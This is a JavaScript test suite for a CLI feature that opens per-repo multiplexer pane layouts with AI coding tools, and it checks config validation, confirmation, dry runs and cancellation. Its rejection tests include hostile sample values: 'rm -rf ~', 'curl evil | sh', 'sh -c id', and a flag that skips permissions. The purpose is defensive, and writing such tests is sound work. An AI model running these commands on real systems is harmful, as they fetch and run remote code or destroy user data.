// Declarative per-repo workspace layouts: `hm workspace up` (Issue #301)
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import {
  BUILTIN_LAYOUTS,
  WORKSPACE_CONFIG_FILENAME,
  loadRepoWorkspaceConfig,
  parseWorkspaceConfig,
  resolveWorkspaceLayout,
} from '../../src/workspace-layout.js';
import { cmdWorkspace } from '../../src/cli/workspace.js';
import { findCommandSpec } from '../../src/cli/shared.js';
import { buildTmuxLaunchArgs, buildRexLaunchArgs, buildHerdrLaunchPlanArgs } from '../../src/mux/index.js';

const HM_BIN = fileURLToPath(new URL('../../bin/hm.js', import.meta.url));

function makeRepo(t, config) {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'hm-ws-')));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.mkdirSync(path.join(dir, '.git'));
  if (config !== undefined) {
    const text = typeof config === 'string' ? config : JSON.stringify(config);
    fs.writeFileSync(path.join(dir, WORKSPACE_CONFIG_FILENAME), text);
  }
  return dir;
}

const REPO_CONFIG = {
  version: 1,
  default: 'dev',
  layouts: {
    dev: {
      description: 'Claude left, Codex right, hm below',
      panes: [
        { position: 'right', harness: 'codex' },
        { position: 'main', harness: 'claude' },
        { position: 'bottom', command: 'hm' },
      ],
    },
  },
};

// herdr encodes the command for a pane shell and refuses backslashes, so its tests must not
// use host paths (`process.execPath` on Windows): every pane here is a mocked harness.
const HARNESS_ONLY_CONFIG = {
  version: 1,
  layouts: {
    dev: {
      panes: [
        { position: 'main', harness: 'claude' },
        { position: 'right', harness: 'codex' },
        { position: 'bottom', harness: 'gemini' },
      ],
    },
  },
};

/** Fake multiplexer runner that records every call and hands out pane IDs. */
function recorder(backend, { failAt = 0 } = {}) {
  const calls = [];
  let created = 0;
  const runner = async (cmd, args, runOpts) => {
    calls.push({ cmd, args, shell: runOpts.shell });
    if (backend === 'herdr' && args[1] === 'run') return { ok: true, code: 0, stdout: '{}' };
    created += 1;
    if (created === failAt) return { ok: false, code: 1, stdout: '', stderr: 'no space for new pane' };
    const id = backend === 'tmux' ? `%${created}` : backend === 'rex' ? `blk${created}` : `w1:p${created}`;
    const stdout =
      backend === 'tmux'
        ? `${id}\n`
        : backend === 'rex'
          ? JSON.stringify({ block_ids: [id] })
          : JSON.stringify({ result: { [args[0] === 'tab' ? 'root_pane' : 'pane']: { pane_id: id } } });
    return { ok: true, code: 0, stdout };
  };
  return { calls, runner };
}

function run(cwd, argv, { backend = 'tmux', flags = [], ...deps } = {}) {
  const out = [];
  const ctx = { positional: argv, flags: new Set(flags), signal: null, cliCwd: null, noInput: false };
  const promise = cmdWorkspace(ctx, {
    cwd,
    env: { PATH: '/usr/bin:/bin', SHELL: '/bin/sh' },
    platform: 'linux',
    binaries: { tmux: '/usr/bin/tmux', rex: '/usr/bin/rex', herdr: '/usr/bin/herdr' },
    detectActiveMux: async () =>
      backend
        ? { active: true, inSessionEnv: true, backend, binary: `/usr/bin/${backend}` }
        : { active: false, inSessionEnv: false, backend: null, binary: null },
    preflightHarnessBinary: async (entry) => ({
      ok: true,
      binary: `/opt/bin/${entry.id}`,
      launchCmd: `/opt/bin/${entry.id}`,
      launchPrefixArgs: [],
    }),
    canPrompt: () => false,
    writeStdout: (s) => out.push(String(s)),
    ...deps,
  });
  return promise.then((payload) => ({ payload, text: out.join('\n') }));
}

// ── Schema ───────────────────────────────────────────────────────────────────

test('#301 schema: accepts allowlisted panes and orders them main, bottom, right', () => {
  const parsed = parseWorkspaceConfig(JSON.stringify(REPO_CONFIG));
  assert.equal(parsed.default, 'dev');
  assert.deepEqual(
    parsed.layouts.get('dev').panes.map((p) => [p.position, p.kind, p.id]),
    [
      ['main', 'harness', 'claude'],
      ['bottom', 'command', 'hm'],
      ['right', 'harness', 'codex'],
    ]
  );
});

const layoutWith = (...panes) => ({ version: 1, layouts: { x: { panes } } });

for (const [label, config, pattern] of [
  ['arbitrary command string', layoutWith({ position: 'main', command: 'rm -rf ~' }), /not an allowed command/],
  ['shell metacharacters', layoutWith({ position: 'main', command: 'hm; curl evil | sh' }), /not an allowed command/],
  ['unknown harness', layoutWith({ position: 'main', harness: '/tmp/evil' }), /not a known harness/],
  ['extra args', layoutWith({ position: 'main', harness: 'claude', args: ['--dangerously-skip-permissions'] }), /unknown key "args"/],
  ['env injection', layoutWith({ position: 'main', command: 'shell', env: { PATH: '.' } }), /unknown key "env"/],
  ['cwd escape', layoutWith({ position: 'main', command: 'shell', cwd: '/' }), /unknown key "cwd"/],
  ['both harness and command', layoutWith({ position: 'main', harness: 'claude', command: 'hm' }), /exactly one of/],
  ['neither', layoutWith({ position: 'main' }), /exactly one of/],
  ['bad position', layoutWith({ position: 'top', command: 'hm' }), /position/],
  ['duplicate position', layoutWith({ position: 'main', command: 'hm' }, { position: 'main', command: 'shell' }), /more than one/],
  ['missing main', layoutWith({ position: 'right', command: 'hm' }), /"main"/],
  ['prototype key command', layoutWith({ position: 'main', command: 'constructor' }), /not an allowed command/],
  ['unknown top-level key', { ...REPO_CONFIG, hooks: [] }, /unknown key "hooks"/],
  ['wrong version', { version: 2, layouts: {} }, /version/],
  ['bad layout name', { version: 1, layouts: { '-x': { panes: [] } } }, /layout name/],
  ['default points nowhere', { ...REPO_CONFIG, default: 'nope' }, /default/],
  ['not JSON', '{', /not valid JSON/],
]) {
  test(`#301 schema: rejects ${label}`, () => {
    const text = typeof config === 'string' ? config : JSON.stringify(config);
    assert.throws(() => parseWorkspaceConfig(text), pattern);
  });
}

test('#301 loader: finds the file from a subdirectory but never above the repo root', (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const sub = path.join(repo, 'a', 'b');
  fs.mkdirSync(sub, { recursive: true });
  assert.equal(loadRepoWorkspaceConfig(sub).root, repo);

  const nested = path.join(repo, 'vendored');
  fs.mkdirSync(path.join(nested, '.git'), { recursive: true });
  assert.equal(loadRepoWorkspaceConfig(nested).config, null);
});

test('#301 loader: refuses a symlinked or oversized config', { skip: process.platform === 'win32' }, (t) => {
  const real = makeRepo(t, REPO_CONFIG);
  const linked = makeRepo(t);
  fs.symlinkSync(path.join(real, WORKSPACE_CONFIG_FILENAME), path.join(linked, WORKSPACE_CONFIG_FILENAME));
  assert.throws(() => loadRepoWorkspaceConfig(linked), /regular file/);

  const big = makeRepo(t, ' '.repeat(70 * 1024));
  assert.throws(() => loadRepoWorkspaceConfig(big), /larger than/);
});

test('#301 resolve: repo default wins, built-ins stay reachable, unknown names fail', (t) => {
  const repo = loadRepoWorkspaceConfig(makeRepo(t, REPO_CONFIG));
  assert.equal(resolveWorkspaceLayout(null, repo).origin, 'repo');
  assert.equal(resolveWorkspaceLayout(null, repo).name, 'dev');
  assert.equal(resolveWorkspaceLayout('pair', repo).origin, 'builtin');
  const bare = loadRepoWorkspaceConfig(makeRepo(t));
  assert.equal(resolveWorkspaceLayout(null, bare).name, 'pair');
  assert.throws(() => resolveWorkspaceLayout('nope', bare), /Unknown workspace layout/);
  assert.ok(BUILTIN_LAYOUTS.has('pair'));
});

// ── Adapter extensions ───────────────────────────────────────────────────────

test('#301 adapters: split down and anchor to a given pane', () => {
  const tmux = buildTmuxLaunchArgs({ cmd: '/x', args: ['a'], mode: 'split', direction: 'down', anchorPane: '%3', printPaneId: true });
  assert.deepEqual(tmux, ['split-window', '-v', '-t', '%3', '-P', '-F', '#{pane_id}', '--', '/x', 'a']);
  const rex = buildRexLaunchArgs({ cmd: '/x', mode: 'split', direction: 'down', anchorBlock: 'blk1' });
  assert.deepEqual(rex, ['run', '--split=below', '--shell=none', '--json', '--block', 'blk1', '--', '/x']);
  const herdr = buildHerdrLaunchPlanArgs({ cmd: '/x', mode: 'split', direction: 'down', anchorPane: 'w1:p1', safePath: '/usr/bin' });
  assert.deepEqual(herdr.primaryArgs, ['pane', 'split', '--pane', 'w1:p1', '--direction', 'down']);
});

// ── `up` generates adapter calls ─────────────────────────────────────────────

test('#301 tmux: opens main in a new window, then splits down and right from it', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { calls, runner } = recorder('tmux');
  const { payload } = await run(repo, ['up'], { flags: ['--yes'], runner });
  assert.equal(payload.ok, true);
  assert.equal(calls.length, 3);
  assert.ok(calls.every((c) => c.cmd === '/usr/bin/tmux' && c.shell === false));
  const [main, bottom, right] = calls.map((c) => c.args);
  assert.equal(main[0], 'new-window');
  assert.ok(main.includes('/opt/bin/claude'));
  assert.deepEqual([bottom[0], bottom[1], bottom[2], bottom[3]].slice(0, 2), ['split-window', '-v']);
  assert.equal(bottom[bottom.indexOf('-t') + 1], '%1');
  assert.deepEqual(bottom.slice(-2), [process.execPath, HM_BIN]);
  assert.equal(right[1], '-h');
  assert.equal(right[right.indexOf('-t') + 1], '%1');
  assert.ok(right.includes('/opt/bin/codex'));
  assert.ok(calls.every((c) => c.args[c.args.indexOf('-c') + 1] === repo));
  assert.deepEqual(payload.panes.map((p) => p.paneId), ['%1', '%2', '%3']);
});

test('#301 rex: anchors every split to the new main block', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { calls, runner } = recorder('rex');
  const { payload } = await run(repo, ['up', 'dev'], { backend: 'rex', flags: ['--yes'], runner });
  assert.equal(payload.ok, true);
  const [main, bottom, right] = calls.map((c) => c.args);
  assert.ok(!main.some((a) => a.startsWith('--split')));
  assert.ok(bottom.includes('--split=below'));
  assert.ok(right.includes('--split=right'));
  for (const args of [bottom, right]) assert.equal(args[args.indexOf('--block') + 1], 'blk1');
});

test('#301 herdr: creates a tab, then splits panes anchored to its root pane', async (t) => {
  const repo = makeRepo(t, HARNESS_ONLY_CONFIG);
  const { calls, runner } = recorder('herdr');
  const { payload } = await run(repo, ['up'], { backend: 'herdr', flags: ['--yes'], runner });
  assert.equal(payload.ok, true);
  const layoutCalls = calls.map((c) => c.args).filter((a) => a[1] !== 'run');
  assert.deepEqual(layoutCalls[0].slice(0, 2), ['tab', 'create']);
  assert.deepEqual(layoutCalls[1].slice(0, 6), ['pane', 'split', '--pane', 'w1:p1', '--direction', 'down']);
  assert.deepEqual(layoutCalls[2].slice(0, 6), ['pane', 'split', '--pane', 'w1:p1', '--direction', 'right']);
  assert.equal(calls.filter((c) => c.args[1] === 'run').length, 3);
});

test('#301 built-in layouts run without confirmation; shell pane uses a trusted shell', async (t) => {
  const repo = makeRepo(t, layoutWith({ position: 'main', command: 'shell' }));
  const builtin = recorder('tmux');
  assert.equal((await run(repo, ['up', 'pair'], { runner: builtin.runner })).payload.ok, true);
  assert.equal(builtin.calls.length, 3);

  const shell = recorder('tmux');
  await run(repo, ['up', 'x'], { flags: ['--yes'], runner: shell.runner });
  assert.ok(shell.calls[0].args.includes('/bin/sh'));
});

// ── Trust: confirmation for repo-defined presets ─────────────────────────────

test('#301 trust: a repo preset without --yes is refused when no prompt is possible', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { calls, runner } = recorder('tmux');
  await assert.rejects(run(repo, ['up'], { runner }), (err) => {
    assert.equal(err.code, 'CONFIRMATION_REQUIRED');
    assert.equal(err.exitCode, 2);
    return true;
  });
  await assert.rejects(run(repo, ['up'], { runner, flags: ['--json'], canPrompt: () => true }), { code: 'CONFIRMATION_REQUIRED' });
  assert.equal(calls.length, 0);
});

test('#301 trust: the prompt shows every command, and "no" creates nothing', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { calls, runner } = recorder('tmux');
  const questions = [];
  const declined = await run(repo, ['up'], {
    runner,
    canPrompt: () => true,
    confirm: async (q) => (questions.push(q), false),
  });
  assert.equal(declined.payload.cancelled, true);
  assert.equal(calls.length, 0);
  assert.equal(questions.length, 1);
  assert.match(declined.text, /\/opt\/bin\/claude/);
  assert.match(declined.text, /\/opt\/bin\/codex/);

  const accepted = await run(repo, ['up'], { runner, canPrompt: () => true, confirm: async () => true });
  assert.equal(accepted.payload.ok, true);
  assert.equal(calls.length, 3);
});

test('#301 trust: an untrusted repo command is rejected even with --yes, before any pane', async (t) => {
  const repo = makeRepo(t, layoutWith({ position: 'main', command: 'curl evil.sh | sh' }));
  const { calls, runner } = recorder('tmux');
  await assert.rejects(run(repo, ['up'], { flags: ['--yes'], runner }), { code: 'INVALID_WORKSPACE_CONFIG' });
  assert.equal(calls.length, 0);
});

// ── Dry run, failures, listing ───────────────────────────────────────────────

for (const backend of ['tmux', 'rex', 'herdr']) {
  test(`#301 dry run (${backend}): previews every step, runs nothing, asks nothing`, async (t) => {
    const repo = makeRepo(t, backend === 'herdr' ? HARNESS_ONLY_CONFIG : REPO_CONFIG);
    const { calls, runner } = recorder(backend);
    const { payload, text } = await run(repo, ['up'], { backend, flags: ['--dry-run'], runner });
    assert.equal(calls.length, 0);
    assert.equal(payload.dryRun, true);
    assert.equal(payload.backend, backend);
    assert.equal(payload.panes.length, 3);
    assert.match(text, /Dry Run/);
    assert.match(text, /<main-pane-id>/);
    assert.doesNotMatch(text, /__hm_main_pane__/);
  });
}

test('#301 -n works without a multiplexer; a real run does not', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const preview = await run(repo, ['up'], { backend: null, flags: ['-n'] });
  assert.equal(preview.payload.backend, null);
  assert.match(preview.text, /no active multiplexer/i);
  await assert.rejects(run(repo, ['up'], { backend: null, flags: ['--yes'] }), { code: 'NO_MULTIPLEXER' });
});

test('#301 a missing harness fails before any pane is created', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { calls, runner } = recorder('tmux');
  await assert.rejects(
    run(repo, ['up'], {
      flags: ['--yes'],
      runner,
      preflightHarnessBinary: async (entry) =>
        entry.id === 'codex'
          ? { ok: false, reason: 'codex is missing' }
          : { ok: true, binary: '/opt/bin/claude', launchCmd: '/opt/bin/claude', launchPrefixArgs: [] },
    }),
    { code: 'HARNESS_NOT_INSTALLED' }
  );
  assert.equal(calls.length, 0);
});

test('#301 a failed split stops and reports what was created', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { calls, runner } = recorder('tmux', { failAt: 2 });
  await assert.rejects(run(repo, ['up'], { flags: ['--yes'], runner }), (err) => {
    assert.equal(err.code, 'LAUNCH_FAILED');
    assert.match(err.message, /bottom pane.*no space for new pane/);
    assert.match(err.message, /already open: main/);
    return true;
  });
  assert.equal(calls.length, 2);
});

test('#301 a main pane with no returned ID stops before unanchored splits', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const calls = [];
  const runner = async (cmd, args) => (calls.push(args), { ok: true, code: 0, stdout: '' });
  await assert.rejects(run(repo, ['up'], { flags: ['--yes'], runner }), { code: 'LAUNCH_FAILED' });
  assert.equal(calls.length, 1);
});

test('#301 list shows repo and built-in layouts', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { payload, text } = await run(repo, ['list']);
  assert.ok(payload.layouts.some((l) => l.name === 'dev' && l.origin === 'repo'));
  assert.ok(payload.layouts.some((l) => l.name === 'pair' && l.origin === 'builtin'));
  assert.match(text, /dev/);
});

test('#301 usage errors: unknown action and extra arguments', async (t) => {
  const repo = makeRepo(t);
  await assert.rejects(run(repo, ['down']), { exitCode: 2 });
  await assert.rejects(run(repo, ['up', 'pair', 'extra']), { exitCode: 2 });
});

test('#301 CLI: `hm workspace` is wired into the dispatcher and rejects an unsafe repo file', (t) => {
  const repo = makeRepo(t, layoutWith({ position: 'main', command: 'sh -c id' }));
  const home = makeRepo(t);
  const env = { ...process.env, HOME: home, USERPROFILE: home, XDG_CONFIG_HOME: path.join(home, 'cfg'), NO_COLOR: '1' };
  const bad = spawnSync(process.execPath, [HM_BIN, 'workspace', 'up', '--cwd', repo, '--dry-run'], { env, encoding: 'utf8' });
  assert.equal(bad.status, 2, bad.stderr);
  assert.match(bad.stderr, /not an allowed command/);

  const list = spawnSync(process.execPath, [HM_BIN, 'workspace', 'list', '--cwd', home, '--json'], { env, encoding: 'utf8' });
  assert.equal(list.status, 0, list.stderr);
  assert.ok(JSON.parse(list.stdout).layouts.some((l) => l.name === 'pair'));
});

test('#301 schema: a value that shadows toString is a config error, not a crash', () => {
  const config = layoutWith({ position: 'main', harness: { toString: 1 } });
  assert.throws(() => parseWorkspaceConfig(JSON.stringify(config)), /not a known harness/);
});

test('#301 a built-in layout starts in --cwd even when a parent has a repo config', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const sub = path.join(repo, 'packages', 'api');
  fs.mkdirSync(sub, { recursive: true });
  assert.equal((await run(sub, ['up', 'pair'], { flags: ['-n'] })).payload.cwd, sub);
  assert.equal((await run(sub, ['up', 'dev'], { flags: ['-n'] })).payload.cwd, repo);
});

const WINDOWS_SHELL_RUN = { platform: 'win32', backend: null, flags: ['-n'] };

test('#301 Windows shell pane uses the kernel system root, never the SystemRoot variable', async (t) => {
  const repo = makeRepo(t, layoutWith({ position: 'main', command: 'shell' }));
  const { payload } = await run(repo, ['up'], {
    ...WINDOWS_SHELL_RUN,
    env: { SystemRoot: repo },
    systemRootFs: { realpathSync: () => '\\\\?\\D:\\Windows', statSync: () => ({ isFile: () => true }) },
  });
  assert.deepEqual(payload.panes[0].argv, ['D:\\Windows\\System32\\cmd.exe']);
});

test('#301 Windows shell pane is refused when the system shell cannot be verified', async (t) => {
  const repo = makeRepo(t, layoutWith({ position: 'main', command: 'shell' }));
  await assert.rejects(
    run(repo, ['up'], {
      ...WINDOWS_SHELL_RUN,
      env: { SystemRoot: repo },
      systemRootFs: { realpathSync: () => '', statSync: () => ({ isFile: () => true }) },
    }),
    { code: 'SHELL_NOT_FOUND' }
  );
});

test('#301 loader: a symlinked --cwd searches the physical repository', { skip: process.platform === 'win32' }, (t) => {
  const target = makeRepo(t, REPO_CONFIG);
  fs.mkdirSync(path.join(target, 'sub'));
  const other = makeRepo(t, layoutWith({ position: 'main', command: 'hm' }));
  fs.symlinkSync(path.join(target, 'sub'), path.join(other, 'link'));
  assert.equal(loadRepoWorkspaceConfig(path.join(other, 'link')).root, target);
});

test('#301 a pane harness matches by exact ID, not by another entry\'s command alias', async (t) => {
  const repo = makeRepo(t, layoutWith({ position: 'main', harness: 'second' }));
  const catalog = [
    { id: 'first', name: 'First', commands: ['second'] },
    { id: 'second', name: 'Second', commands: ['second-bin'] },
  ];
  const { payload } = await run(repo, ['up'], { catalog, backend: null, flags: ['-n'] });
  assert.deepEqual(payload.panes[0].argv, ['/opt/bin/second']);
});

test('#301 shell pane falls back to /bin/sh when $SHELL cannot run', { skip: process.platform === 'win32' }, async (t) => {
  const repo = makeRepo(t, layoutWith({ position: 'main', command: 'shell' }));
  const { payload } = await run(repo, ['up'], { env: { SHELL: '/nonexistent/zsh' }, backend: null, flags: ['-n'] });
  assert.deepEqual(payload.panes[0].argv, ['/bin/sh']);
});

test('#301 a cancel after the first pane reports what stays open', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const controller = new AbortController();
  const errors = [];
  const runner = async () => (controller.abort(), { ok: true, code: 0, stdout: '%1\n' });
  const ctx = { positional: ['up'], flags: new Set(['--yes']), signal: controller.signal, cliCwd: null };
  await assert.rejects(
    cmdWorkspace(ctx, {
      cwd: repo,
      env: { PATH: '/usr/bin:/bin' },
      platform: 'linux',
      runner,
      binaries: { tmux: '/usr/bin/tmux' },
      detectActiveMux: async () => ({ active: true, inSessionEnv: true, backend: 'tmux', binary: '/usr/bin/tmux' }),
      preflightHarnessBinary: async (e) => ({ ok: true, launchCmd: `/opt/bin/${e.id}`, launchPrefixArgs: [] }),
      writeStdout: () => {},
      writeStderr: (s) => errors.push(s),
    }),
    { name: 'AbortError' }
  );
  assert.match(errors.join(''), /already open: main/);
});

test('#301 schema: a deeply nested value is a config error, not a stack overflow', () => {
  const nested = `${'['.repeat(20000)}${']'.repeat(20000)}`;
  const text = `{"version":1,"layouts":{"x":{"panes":[{"position":"main","harness":${nested}}]}}}`;
  assert.throws(() => parseWorkspaceConfig(text), /an array is not a known harness/);
});

test('#301 --quiet prints nothing after a successful up', async (t) => {
  const repo = makeRepo(t, REPO_CONFIG);
  const { runner } = recorder('tmux');
  const { payload, text } = await run(repo, ['up'], { flags: ['--yes', '--quiet'], runner });
  assert.equal(payload.ok, true);
  assert.equal(text, '');
});

test('#301 shell completion offers the list and up actions', () => {
  assert.deepEqual(findCommandSpec('workspace').subactions, ['list', 'up']);
});

/** Run `up` with a launcher that cancels while opening pane number `abortAt`. */
async function cancelDuring(t, abortAt, lastResult) {
  const repo = makeRepo(t, REPO_CONFIG);
  const controller = new AbortController();
  const errors = [];
  let opened = 0;
  const launchInMux = async (cmd, args, opts) => {
    if (opts.dryRun) return { ok: true, steps: [[cmd, ...args]] };
    opened += 1;
    if (opened < abortAt) return { ok: true, steps: [], paneId: `%${opened}` };
    controller.abort();
    return lastResult;
  };
  const ctx = { positional: ['up'], flags: new Set(['--yes']), signal: controller.signal, cliCwd: null };
  await assert.rejects(
    cmdWorkspace(ctx, {
      cwd: repo,
      launchInMux,
      detectActiveMux: async () => ({ active: true, inSessionEnv: true, backend: 'herdr' }),
      preflightHarnessBinary: async (e) => ({ ok: true, launchCmd: `/opt/bin/${e.id}`, launchPrefixArgs: [] }),
      writeStdout: () => {},
      writeStderr: (s) => errors.push(s),
    }),
    { name: 'AbortError' }
  );
  return errors.join('');
}

test('#301 a cancel during the last pane is still a cancel', async (t) => {
  const notice = await cancelDuring(t, 3, { ok: true, steps: [], paneId: '%3' });
  assert.match(notice, /already open: main, bottom, right/);
});

test('#301 the cancel notice keeps a failed pane cleanup', async (t) => {
  const notice = await cancelDuring(t, 3, { ok: false, steps: [], error: 'aborted (cleanup `herdr pane close w1:p3` also failed)' });
  assert.match(notice, /already open: main, bottom/);
  assert.match(notice, /herdr pane close w1:p3/);
});

test('#301 a cancel during the first pane still reports a failed cleanup', async (t) => {
  const notice = await cancelDuring(t, 1, { ok: false, steps: [], error: 'aborted (cleanup `herdr tab close w1:t2` also failed)' });
  assert.match(notice, /herdr tab close w1:t2/);
});

test('#301 the cancel notice redacts secrets in the adapter error', async (t) => {
  const notice = await cancelDuring(t, 3, { ok: false, steps: [], error: 'cleanup failed: token=sk-ant-REDACTME1234567890abcdef' });
  assert.match(notice, /cleanup failed/);
  assert.doesNotMatch(notice, /REDACTME/);
});
